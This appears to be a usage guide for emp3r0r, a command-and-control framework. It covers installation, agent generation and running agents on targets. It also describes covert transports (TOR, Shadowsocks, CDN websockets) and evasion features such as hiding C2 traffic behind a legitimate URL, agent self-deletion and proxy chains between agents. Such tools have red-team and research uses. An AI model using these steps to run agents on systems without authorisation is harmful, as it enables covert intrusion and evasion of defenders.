# **emp3r0r Command and Control (C2) Framework**

## Overview
**emp3r0r** is a C2 framework that enables remote management of targets (agents) via a terminal UI. It supports a variety of transport mechanisms for secure communication.

### Key Features:
- **Secure Transport**: HTTP2 via TLS, Shadowsocks (TCP/UDP), TOR, CDN via Websocket.
- **Cross-Platform**: Supports Linux on all CPU architectures, Windows (386/amd64).
- **Flexible Configuration**: Customizable installation paths, agent generation, and communication methods.

---

## **Installation**

### 1. Download and Install
- **Option 1**: Clone and build from source:
  ```bash
  git clone https://github.com/jm33-m0/emp3r0r.git
  ./emp3r0r --release
  ```
- **Option 2**: Download the latest release from [emp3r0r releases](https://github.com/jm33-m0/emp3r0r/releases).
  - Extract files and install:
    ```bash
    ./emp3r0r --install
    ```

### 2. Custom Installation
- By default, emp3r0r installs to `/usr/local/lib/emp3r0r`.
- To install in a custom directory:
  ```bash
  PREFIX=/custom/path ./emp3r0r --install
  ```

### 3. Launch C2 UI
Ensure `tmux` is installed to view the terminal UI. On the first run, a server certificate is generated, requiring input for the C2 server's name.

---

## **Configuring and Running emp3r0r C2**

### 1. Start C2 Server
- After installation, run the following command to launch the C2 UI:
  ```bash
  emp3r0r
  ```

### 2. Generate Agent Executables
- Enter the agent builder:
  ```bash
  use gen_agent
  ```
- Set desired options for the agent using the `set <option> <value>` command:
  - **Example**: Set the C2 server address:
    ```bash
    set cc_host example.com
    ```
- Once configurations are set, generate the agent binary:
  ```bash
  run
  ```
- The agent binary will be saved in `~/.emp3r0r`.

### 3. Upgrade Agents
To upgrade an agent on a connected target:
```bash
upgrade_agent
```

---

## **Communication Methods**

### 1. **HTTP2 via TLS** (Default)
- Secure communication using HTTP2 over TLS is enabled by default.

### 2. **Shadowsocks with Optional KCP**
- Shadowsocks obfuscates traffic to bypass deep packet inspection (DPI).
- **KCP** (optional): Converts C2 traffic to UDP for better performance. Can be enabled when using Shadowsocks.

### 3. **TOR (Onion Routing)**
- Set up a hidden service and use an onion address as the C2 server.
- Agent can connect via a local TOR proxy (default `socks5://127.0.0.1:9050`).

### 4. **CDN via Websocket**
- Use a CDN to forward websocket traffic to the C2 server.
- **Example setup**: Nginx proxying websocket traffic to the emp3r0r C2.

### 5. **Upstream Proxy**
- Support for connecting agents through HTTP or SOCKS proxies.

---

## **Agent Options and Features**

### 1. **C2 Indicator**
- Configure a "legit" URL (e.g., `https://github.com`) to hide C2 traffic. The agent checks this URL to decide whether to connect to the C2 server.

### 2. **Auto Proxy**
- Agents can communicate and form a proxy chain using UDP broadcasting. This allows agents without direct internet access to route traffic through other connected agents.

### 3. **DNS over HTTPS (DoH)**
- Agents can use DNS over HTTPS to securely resolve domain names for C2 connections.

---

## **Command-Line Options and Environment Variables**

- **VERBOSE=true**: Enable logging for agents.
- **PERSISTENT=true**: Prevent agent from self-deleting.
- **REPLACE_AGENT=true**: Replace existing agent process on the target.
- **ELVSH=true**: Run the agent as an interactive `elvsh` shell.
- **-version**: View agent version.

---

## **Advanced Features**

### 1. **Bring Agents to C2**
- This feature allows one connected agent to proxy another agent (which cannot directly connect to C2) by acting as an intermediary.
  - **Example Command**:
    ```bash
    use bring2cc
    set target 192.168.1.10
    ```

---

## **Running Agents**

### 1. **Direct Connection**
- Run the agent binary directly on the target system:
  ```bash
  ./agent
  ```

### 2. **TOR Connection**
- Start a TOR proxy on the target system, and then run the agent:
  ```bash
  ./agent
  ```

### 3. **CDN Connection**
- Use your domain name as the C2 server and specify the CDN proxy when generating the agent:
  ```bash
  set cc_host wss://yourcdn.com/emp3r0r
  ```